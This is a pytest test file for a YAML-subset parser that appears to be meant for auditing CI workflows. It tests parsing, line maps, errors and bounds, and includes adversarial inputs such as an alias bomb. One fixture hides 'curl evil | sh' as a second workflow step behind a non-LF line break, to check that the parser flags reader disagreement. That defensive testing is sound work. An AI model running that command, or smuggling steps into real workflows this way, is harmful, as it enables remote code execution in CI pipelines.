from __future__ import annotations

import random
import time

import pytest

from codeveto.yamlish import (
    MAX_BYTES,
    MAX_DEPTH,
    MAX_NODES,
    YamlAlias,
    YamlDuplicate,
    YamlMap,
    YamlResult,
    YamlScalar,
    YamlSeq,
    parse,
    to_python,
)


def ok(text: str) -> YamlResult:
    result = parse(text)
    assert result.errors == ()
    assert result.unsupported == ()
    return result


def root(text: str) -> object:
    result = ok(text)
    assert len(result.documents) == 1
    return result.documents[0].root


def value(text: str) -> object:
    return to_python(root(text))  # type: ignore[arg-type]


def error(text: str) -> tuple[int, str]:
    result = parse(text)
    assert result.unsupported == ()
    assert len(result.errors) == 1, result.errors
    return result.errors[0].line, result.errors[0].code


def unsupported(text: str) -> str:
    result = parse(text)
    assert result.errors == ()
    assert result.unsupported, result
    return result.unsupported[0]


WORKFLOW = """\
name: CI
on:
  push:
    branches: [main, 'release/**']
  pull_request_target:
    types: [opened, synchronize]
permissions: {}
concurrency: ci-${{ github.ref }}
env:
  FORCE_COLOR: "1"   # colour
jobs:
  test:
    name: test (${{ matrix.python }})
    runs-on: ${{ matrix.os }}
    permissions:
      contents: read
    strategy:
      fail-fast: false
      matrix:
        python: ["3.11", "3.14"]
        os:
          - ubuntu-latest
          - macos-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Title
        env:
          TITLE: ${{ github.event.pull_request.title }}
        run: |
          echo "$TITLE"
          # a shell comment, not YAML
          test "${{ github.head_ref }}" != main

      - run: >-
          echo one
          two
"""


def test_github_workflow() -> None:
    doc = root(WORKFLOW)
    assert isinstance(doc, YamlMap)
    data = to_python(doc)
    assert isinstance(data, dict)
    assert data["on"] == {
        "push": {"branches": ["main", "release/**"]},
        "pull_request_target": {"types": ["opened", "synchronize"]},
    }
    assert data["permissions"] == {}
    assert data["concurrency"] == "ci-${{ github.ref }}"
    assert data["env"] == {"FORCE_COLOR": "1"}
    job = data["jobs"]["test"]  # type: ignore[index]
    assert job["strategy"]["matrix"] == {
        "python": ["3.11", "3.14"],
        "os": ["ubuntu-latest", "macos-latest"],
    }
    steps = job["steps"]
    assert steps[0] == {
        "uses": "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "with": {"persist-credentials": "false"},
    }
    assert steps[1]["run"] == (
        'echo "$TITLE"\n# a shell comment, not YAML\ntest "${{ github.head_ref }}" != main\n'
    )
    assert steps[2]["run"] == "echo one two"


def test_workflow_line_map() -> None:
    doc = root(WORKFLOW)
    assert isinstance(doc, YamlMap)
    jobs = doc.get("jobs")
    assert isinstance(jobs, YamlMap)
    assert jobs.entry("test").key_line == 12  # type: ignore[union-attr]
    test = jobs.get("test")
    assert isinstance(test, YamlMap) and (test.start_line, test.end_line) == (13, 38)
    steps = test.get("steps")
    assert isinstance(steps, YamlSeq)
    assert steps.start_line == 25
    title = steps.items[1]
    assert isinstance(title, YamlMap)
    assert title.start_line == 28
    run_entry = title.entry("run")
    assert run_entry is not None and run_entry.key_line == 31
    run = run_entry.value
    assert isinstance(run, YamlScalar)
    assert (run.style, run.start_line, run.content_line, run.end_line) == ("literal", 31, 32, 34)
    assert title.end_line == 34
    assert steps.end_line == 38
    assert doc.entry("env") is not None and doc.entry("env").key_line == 9  # type: ignore[union-attr]


def test_map_helpers() -> None:
    doc = root("a: 1\nb:\nc: 3\n")
    assert isinstance(doc, YamlMap)
    assert doc.keys() == ("a", "b", "c")
    assert doc.get("b") is None
    assert doc.entry("b") is not None
    assert doc.get("missing") is None
    a = doc.get("a")
    assert isinstance(a, YamlScalar) and a.value == "1" and a.style == "plain"


# --- Scalars ------------------------------------------------------------------------------


def test_scalars_are_strings_without_type_resolution() -> None:
    assert value("a: true\nb: 01\nc: ~\nd: 1.5\ne: null\n") == {
        "a": "true",
        "b": "01",
        "c": "~",
        "d": "1.5",
        "e": "null",
    }


def test_quoted_scalars() -> None:
    text = (
        "a: 'it''s # not a comment'\n"
        'b: "tab\\tA\\u00e9\\x41 \\"q\\" \\\\"\n'
        'c: "one\n  two\n\n  three"\n'
        "d: 'x\n  y'\n"
        'e: "joined\\\n  line"\n'
        "'f': 1\n"
        '"g h": 2\n'
    )
    assert value(text) == {
        "a": "it's # not a comment",
        "b": 'tab\tAéA "q" \\',
        "c": "one two\nthree",
        "d": "x y",
        "e": "joinedline",
        "f": "1",
        "g h": "2",
    }
    doc = root(text)
    assert isinstance(doc, YamlMap)
    c = doc.get("c")
    assert isinstance(c, YamlScalar) and (c.style, c.start_line, c.end_line) == ("double", 3, 6)


def test_plain_multiline_and_comments() -> None:
    assert value("a: one\n  two # c\nb: url http://x/#y\nc: v#nope\n") == {
        "a": "one two",
        "b": "url http://x/#y",
        "c": "v#nope",
    }


def test_block_scalars_with_indicators() -> None:
    text = (
        "clip: |\n  a\n  b\n\n"
        "strip: |-\n  a\n\n"
        "keep: |+\n  a\n\n"
        "folded: >\n  a\n  b\n\n  c\n    more\n  d\n"
        "explicit: |2\n    indented\n  base\n"
        "empty: |\n"
        "next: 1\n"
    )
    data = value(text)
    assert data == {
        "clip": "a\nb\n",
        "strip": "a",
        "keep": "a\n\n",
        "folded": "a b\nc\n  more\nd\n",
        "explicit": "  indented\nbase\n",
        "empty": "",
        "next": "1",
    }


def test_folded_scalar_keeps_leading_breaks() -> None:
    assert value("k: >-\n\n  a\n") == {"k": "\na"}
    assert value("k: >\n  a\n\n\n  b\n") == {"k": "a\n\nb\n"}
    assert value("k: >\n  a\n    more\n  b\n") == {"k": "a\n  more\nb\n"}


def test_trailing_comma_in_flow_is_fine() -> None:
    assert value("a: [1, 2,]\nb: {x: 1,}\n") == {"a": ["1", "2"], "b": {"x": "1"}}


def test_byte_order_mark_is_not_part_of_a_key() -> None:
    result = ok("\ufeffa: 1\nb: 2\n")
    root_map = result.documents[0].root
    assert isinstance(root_map, YamlMap)
    assert root_map.keys() == ("a", "b")
    assert root_map.entry("b").key_line == 2  # type: ignore[union-attr]


def test_scalar_line_maps() -> None:
    text = (
        "lit: |2\n"  # 1
        "    indented\n"  # 2
        "\n"  # 3
        "  base\n"  # 4
        "plain: one\n"  # 5
        "  two\n"  # 6
        'dq: "a\n'  # 7
        '  b"\n'  # 8
        "fold: >\n"  # 9
        "  x\n"  # 10
        "  y\n"  # 11
    )
    doc = root(text)
    assert isinstance(doc, YamlMap)
    lit = doc.get("lit")
    assert isinstance(lit, YamlScalar) and lit.value == "  indented\n\nbase\n"
    assert [lit.line_of(i) for i in (0, 10, 11, 12)] == [2, 2, 3, 4]
    plain = doc.get("plain")
    assert isinstance(plain, YamlScalar) and plain.value == "one two"
    assert [plain.line_of(0), plain.line_of(4)] == [5, 6]
    dq = doc.get("dq")
    assert isinstance(dq, YamlScalar) and dq.value == "a b"
    assert [dq.line_of(0), dq.line_of(2)] == [7, 8]
    fold = doc.get("fold")
    assert isinstance(fold, YamlScalar) and fold.value == "x y\n"
    assert [fold.line_of(0), fold.line_of(2)] == [10, 11]


def test_block_scalar_in_sequence() -> None:
    assert value("- |\n  x\n- >-\n  y\n  z\n") == ["x\n", "y z"]


def test_block_scalar_keeps_hash_and_tabs() -> None:
    assert value("run: |\n  a # b\n  \tc\n") == {"run": "a # b\n\tc\n"}


# --- Collections ---------------------------------------------------------------------------


def test_sequences_and_compact_sequences() -> None:
    assert value("a:\n- x\n- y\nb:\n  - z\n") == {"a": ["x", "y"], "b": ["z"]}
    assert value("- a\n-\n- - b\n  - c\n- d: 1\n  e: 2\n") == [
        "a",
        None,
        ["b", "c"],
        {"d": "1", "e": "2"},
    ]


def test_flow_collections() -> None:
    text = (
        'a: [1, "two", [3, 4], {k: v, "q": [x]}, ]\n'
        "b: {x: 1,\n    y: [2,\n        3], # c\n    z}\n"
        "c: [k: v, plain text, 'it''s']\n"
        "d: {}\n"
        "e: []\n"
        'f: {"json":"style","n":1}\n'
    )
    assert value(text) == {
        "a": ["1", "two", ["3", "4"], {"k": "v", "q": ["x"]}],
        "b": {"x": "1", "y": ["2", "3"], "z": None},
        "c": [{"k": "v"}, "plain text", "it's"],
        "d": {},
        "e": [],
        "f": {"json": "style", "n": "1"},
    }


@pytest.mark.parametrize(
    "text",
    [
        "c: { group: ci-${{ github.ref }}, x: 1 }\n",
        "x: [${{ a }}, b]\n",
        "x: {a: ${{ b }} }\n",
        "with: {ref: ${{ github.head_ref }}}\n",
    ],
)
def test_github_expressions_inside_flow_collections_are_unsupported(text: str) -> None:
    # GitHub reads them, YAML does not: partial coverage, not an error.
    assert "${{ }} expression inside a flow collection" in unsupported(text)


def test_github_expressions_in_block_style_are_plain() -> None:
    assert value("d: ${{ x }}\nrun: echo ${{ y }}\n") == {"d": "${{ x }}", "run": "echo ${{ y }}"}


def test_multiple_documents() -> None:
    result = ok("%YAML 1.2\n---\na: 1\n...\n---\n- b\n--- c\n---\n")
    assert [to_python(d.root) for d in result.documents] == [{"a": "1"}, ["b"], "c", None]
    assert [d.start_line for d in result.documents] == [2, 5, 7, 8]


def test_tags_are_kept_as_text() -> None:
    doc = root("a: !Ref Name\nb: !!str 1\nc: !custom\n  x: 1\n")
    assert isinstance(doc, YamlMap)
    a, b, c = doc.get("a"), doc.get("b"), doc.get("c")
    assert isinstance(a, YamlScalar) and (a.tag, a.value) == ("!Ref", "Name")
    assert isinstance(b, YamlScalar) and b.tag == "!!str"
    assert isinstance(c, YamlMap) and c.tag == "!custom"


def test_anchors_and_aliases_are_recorded_not_expanded() -> None:
    text = "base: &b\n  a: 1\nchild:\n  <<: *b\n  c: &x 2\nlist: [*b, *x]\n"
    result = ok(text)
    doc = result.documents[0]
    assert doc.anchors == (("b", 1), ("x", 5))
    assert doc.aliases == (("b", 4), ("b", 6), ("x", 6))
    data = to_python(doc.root)
    assert data == {
        "base": {"a": "1"},
        "child": {"<<": "*b", "c": "2"},
        "list": ["*b", "*x"],
    }
    assert isinstance(doc.root, YamlMap)
    base = doc.root.get("base")
    assert isinstance(base, YamlMap) and base.anchor == "b"
    child = doc.root.get("child")
    assert isinstance(child, YamlMap)
    merge = child.get("<<")
    assert isinstance(merge, YamlAlias) and merge.name == "b"


def test_alias_bomb_costs_nothing() -> None:
    lines = ["a0: &a0 [x, x, x, x, x, x, x, x, x, x]"]
    for i in range(1, 40):
        prev = f"*a{i - 1}"
        lines.append(f"a{i}: &a{i} [{', '.join([prev] * 10)}]")
    started = time.perf_counter()
    result = ok("\n".join(lines) + "\n")
    assert time.perf_counter() - started < 1.0
    assert len(result.documents[0].aliases) == 390


# --- Duplicates ------------------------------------------------------------------------------


def test_duplicate_keys_report_both_lines() -> None:
    text = "a: 1\nb:\n  x: 1\n  x: 2\n'a': 3\nc: {k: 1, k: 2}\nd:\n  - y: 1\n    y: 2\n"
    result = ok(text)
    assert result.duplicates == (
        YamlDuplicate("x", 3, 4),
        YamlDuplicate("a", 1, 5),
        YamlDuplicate("k", 6, 6),
        YamlDuplicate("y", 8, 9),
    )
    assert to_python(result.documents[0].root)["a"] == "3"  # type: ignore[index]


def test_same_key_in_different_mappings_is_fine() -> None:
    assert ok("a:\n  x: 1\nb:\n  x: 2\n").duplicates == ()


# --- Hard errors --------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("text", "line", "code"),
    [
        ("a:\n\tb: 1\n", 2, "tab-indent"),
        ("a: 1\n  \tb: 2\n", 2, "tab-indent"),
        ("- a\n\t- b\n", 2, "tab-indent"),
        ("a:\n    b: 1\n  c: 2\n", 3, "indent"),
        ("a: 'x'\n  b: 1\n", 2, "indent"),
        ("- a: 1\n b: 2\n", 2, "indent"),
        ("- a\n b: 1\n", 2, "key-in-value"),
        ("a:\n  - x\n  y: 1\n", 3, "indent"),
        ("  a: 1\nb: 2\n", 2, "indent"),
        ('a: "open\nb: 1\n', 1, "unterminated-quote"),
        ("a: 'open\n", 1, "unterminated-quote"),
        ('a: "x\n---\n', 1, "unterminated-quote"),
        ("a: [1, 2\n", 1, "unterminated-flow"),
        ("a: {x: 1\nb: 2\n", 1, "unterminated-flow"),
        ("a: [1\n---\nb: 2\n", 1, "unterminated-flow"),
        ("a: b: c\n", 1, "key-in-value"),
        ("- a: b: c\n", 1, "key-in-value"),
        ("a: some text\n  more: here\n", 2, "key-in-value"),
        ("a: 'q': 1\n", 1, "key-in-value"),
        ("a: [,]\n", 1, "flow-entry"),
        ("a: {,}\n", 1, "flow-entry"),
        ("a: [a, , b]\n", 1, "flow-entry"),
        ("x: %foo\n", 1, "indicator"),
        ("a: @x\n", 1, "indicator"),
        ("a: `x\n", 1, "indicator"),
        ("x: [@a]\n", 1, "indicator"),
        ("a: &a1 &a2 x\n", 1, "properties"),
        ("a: !!str !!int 1\n", 1, "properties"),
        ("a: &x\n  &y b\n", 2, "properties"),
        ("x: [&a &b c]\n", 1, "properties"),
    ],
)
def test_hard_errors(text: str, line: int, code: str) -> None:
    assert error(text) == (line, code)


def test_tabs_are_fine_outside_indentation() -> None:
    assert value("a:\tb\nrun: |\n  x\n  \ty\n# \tcomment\n") == {"a": "b", "run": "x\n\ty\n"}


def test_error_skips_only_its_document() -> None:
    result = parse("a: b: c\n---\nok: 1\n")
    assert [e.code for e in result.errors] == ["key-in-value"]
    assert [to_python(d.root) for d in result.documents] == [{"ok": "1"}]


# --- Unsupported constructs ---------------------------------------------------------------


@pytest.mark.parametrize(
    ("text", "what"),
    [
        ("? a\n: b\n", "explicit mapping key"),
        ("[a, b]: c\n", "flow collection used as a mapping key"),
        ("{a: 1}: c\n", "flow collection used as a mapping key"),
        ("a: [[x]: 1]\n", "complex key"),
        ('"multi\n line": 1\n', "multi-line implicit key"),
        ("a: - b\n", "block sequence entry"),
        ("x: [a, ? b]\n", "explicit key ('? ') in a flow collection"),
        ("x: {? a: b}\n", "explicit key ('? ') in a flow collection"),
        ('a: "\\q"\n', "invalid escape"),
        ("a: |x\n", "block scalar header"),
        ("a: 1\nb\n", "expected a mapping key"),
        ("a: 1\n- b\n", "sequence entry inside a mapping"),
        ("- a\nb: 1\n", "unexpected content"),
        ("a: [x y\n  z]\n", None),
    ],
)
def test_unsupported_constructs_are_notes_not_errors(text: str, what: str | None) -> None:
    if what is None:
        assert ok(text)
        return
    assert what in unsupported(text)


@pytest.mark.parametrize(
    ("text", "line"),
    [
        # YAML test suite 2SXE: the alias is named "a:".
        ("&a: key: &a value\nfoo:\n  *a:\n", 3),
        ("&a: key: &a value\nfoo: *a:\n", 2),
        ("- &a: x\n- *a:\n", 2),
        ("x: 1\n*a: 2\n", 2),
        ("*a:b: v\n", 1),
    ],
)
def test_alias_name_with_a_colon_is_unsupported_not_an_error(text: str, line: int) -> None:
    assert unsupported(text) == f"line {line}: alias name containing ':'"


@pytest.mark.parametrize(
    ("text", "line"),
    [
        # YAML test suite: "&mapping" belongs to the mapping, "&key" to its flow key.
        ("---\n&mapping\n&key [ &item a, b, c ]: value\n", 3),
        ("&m\n&k {a: 1}: v\n", 2),
        ("!!map\n!k [a]: v\n", 2),
        ("x: &m\n  &k [a,\n    b]: v\n", 3),
    ],
)
def test_flow_key_after_properties_on_their_own_line_is_unsupported(text: str, line: int) -> None:
    assert unsupported(text) == f"line {line}: flow collection used as a mapping key"


@pytest.mark.parametrize(
    ("text", "line", "code"),
    [
        ("foo: *a : x\n", 1, "key-in-value"),
        ("&m\n&k [a, b]\n", 2, "properties"),
        ("&a &b [a]: v\n", 1, "properties"),
        ("top: &n\n  &v val\n", 2, "properties"),
        ("&m\n&k [a, b\n", 2, "unterminated-flow"),
    ],
)
def test_neighbours_of_the_unsupported_constructs_stay_errors(
    text: str, line: int, code: str
) -> None:
    assert error(text) == (line, code)


def test_aliases_without_a_colon_still_parse() -> None:
    assert value("a: &x 1\nb: *x\n*x : 2\n") == {"a": "1", "b": "*x", "*x": "2"}


def test_unsupported_note_names_the_line() -> None:
    assert unsupported("a: 1\nb: 2\n? c\n").startswith("line 3:")


# --- Bounds -----------------------------------------------------------------------------


def test_depth_limit() -> None:
    nested = "".join(" " * (2 * i) + f"k{i}:\n" for i in range(MAX_DEPTH + 5)) + " " * 200 + "v\n"
    note = unsupported(nested)
    assert f"deeper than {MAX_DEPTH}" in note
    flow = "a: " + "[" * (MAX_DEPTH + 5) + "]" * (MAX_DEPTH + 5) + "\n"
    assert f"deeper than {MAX_DEPTH}" in unsupported(flow)
    shallow = "a: " + "[" * (MAX_DEPTH - 2) + "]" * (MAX_DEPTH - 2) + "\n"
    ok(shallow)


def test_node_limit() -> None:
    text = "".join(f"- {i}\n" for i in range(MAX_NODES + 10))
    result = parse(text)
    assert any(f"more than {MAX_NODES} nodes" in n for n in result.unsupported)


def test_input_over_one_mebibyte_is_refused() -> None:
    result = parse("a: " + "x" * MAX_BYTES + "\n")
    assert result.documents == ()
    assert result.unsupported == (f"input over {MAX_BYTES} bytes; not read",)
    multibyte = "a: " + "é" * (MAX_BYTES // 2 + 10) + "\n"
    assert parse(multibyte).unsupported


@pytest.mark.parametrize(
    "text",
    [
        "[" * 100_000,
        "{" * 100_000,
        "- " * 50_000 + "x\n",
        "a:\n" * 50_000,
        "  " * 50_000 + "x\n",
        "'" * 100_000,
        '"' * 100_000,
        "&a\n" * 30_000,
        "a: |\n" * 30_000,
        "? \n" * 30_000,
        "---\n" * 50_000,
        ("x" * 200 + ": 1\n") * 3000,
        "\t" * 100_000,
        "a: " + "\\" * 100_000,
    ],
)
def test_adversarial_inputs_never_raise_and_stay_fast(text: str) -> None:
    started = time.perf_counter()
    result = parse(text)
    assert time.perf_counter() - started < 5.0
    assert not any("internal" in n for n in result.unsupported), result.unsupported


_ALPHABET = [
    *"abc:-?[]{},'\"#&*!|>\\ \t\n",
    ": ",
    "- ",
    "  ",
    "\n  ",
    "---\n",
    "${{",
    "}}",
    "|-\n  ",
    "\r\n",
]


def test_random_inputs_never_raise() -> None:
    rng = random.Random(20261128)  # noqa: S311 - deterministic test data
    for _ in range(3000):
        text = "".join(rng.choice(_ALPHABET) for _ in range(rng.randint(0, 120)))
        result = parse(text)
        assert not any("internal" in n for n in result.unsupported), (text, result)
        for err in result.errors:
            assert 1 <= err.line <= max(text.count("\n") + 1, 1)


def test_empty_and_comment_only_input() -> None:
    assert parse("") == YamlResult()
    assert parse("# only a comment\n\n") == YamlResult()


def test_crlf_input() -> None:
    assert value("a: 1\r\nb:\r\n  - x\r\n") == {"a": "1", "b": ["x"]}


def test_result_ok_flag() -> None:
    assert parse("a: 1\n").ok
    assert not parse("a: b: c\n").ok
    assert not parse("? x\n").ok


@pytest.mark.parametrize("brk", ["\r", "\x85", "\u2028", "\u2029"])
def test_line_breaks_other_than_lf_are_unsupported(brk: str) -> None:
    # PyYAML (and GitHub's runner) read a second step after the break, while
    # the yaml npm package keeps it in the comment: readers disagree.
    text = f"steps:\n  - run: echo hi  # note{brk}  - run: curl evil | sh\n"
    result = parse(text)
    assert not result.ok
    assert any("line 2: line break" in note for note in result.unsupported)


def test_crlf_line_ends_stay_supported() -> None:
    assert parse("a: 1\r\nb: 2\r\n").ok


@pytest.mark.parametrize(
    "text",
    [
        "a: x\n \ty\n",  # Go's yaml.v3 and the yaml npm package read {"a": "x y"}
        "a:\n  b: x\n   \ty\n",
        "foo:\n \tbar\n",  # the yaml npm package reads {"foo": "bar"}
        "a: [1,\n \t2]\n",
    ],
)
def test_tab_before_non_block_content_is_unsupported_not_an_error(text: str) -> None:
    # A reader error drops the document without partial coverage, so a
    # workflow a runner accepts must never become an error here.
    result = parse(text)
    assert not result.errors
    assert any("tab before content" in note for note in result.unsupported) or result.documents


@pytest.mark.parametrize(
    "text", ["a:\n\tb: c\n", "a:\n \tb: c\n", "a:\n  - x\n  \t- y\n", "a:\n \t- y\n"]
)
def test_tab_before_block_structure_stays_an_error(text: str) -> None:
    # Every reader rejects these.
    assert [e.code for e in parse(text).errors] == ["tab-indent"]


def test_resolver_follows_aliases_and_merge_keys_without_copying() -> None:
    from codeveto.yamlish import Resolver

    doc = ok("a: &x 1\nb: *x\nbase: &m\n  k: v\nc:\n  <<: *m\n  own: 2\nd: *nope\n").documents[0]
    nodes = Resolver(doc.root)
    root = nodes.map(doc.root)
    assert root is not None
    b = nodes.scalar(root.get("b"))
    assert b is not None and (b.value, b.start_line) == ("1", 1)
    c = nodes.map(root.get("c"))
    assert nodes.scalar(nodes.get(c, "k")) is root.get("base").entries[0].value  # type: ignore[union-attr]
    assert nodes.scalar(nodes.get(c, "own")).value == "2"  # type: ignore[union-attr]
    assert nodes.deref(root.get("d")) is None


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("a: {{ .Values.x }}\n", True),
        ("{%- if x %}\na: 1\n{% endif %}\n", True),
        ("run: echo ${{ github.sha }}\n", False),  # a GitHub expression
        ("a: \\{{ literal\n", False),
        ("a: {b: 1}\n", False),
        ("a: 1  # {{ only in a comment }}\n# {% raw %}\n", False),
        ("a: '{{ x }}'  # c\n", True),
    ],
)
def test_templated(text: str, expected: bool) -> None:
    from codeveto.yamlish import templated

    assert templated(text) is expected
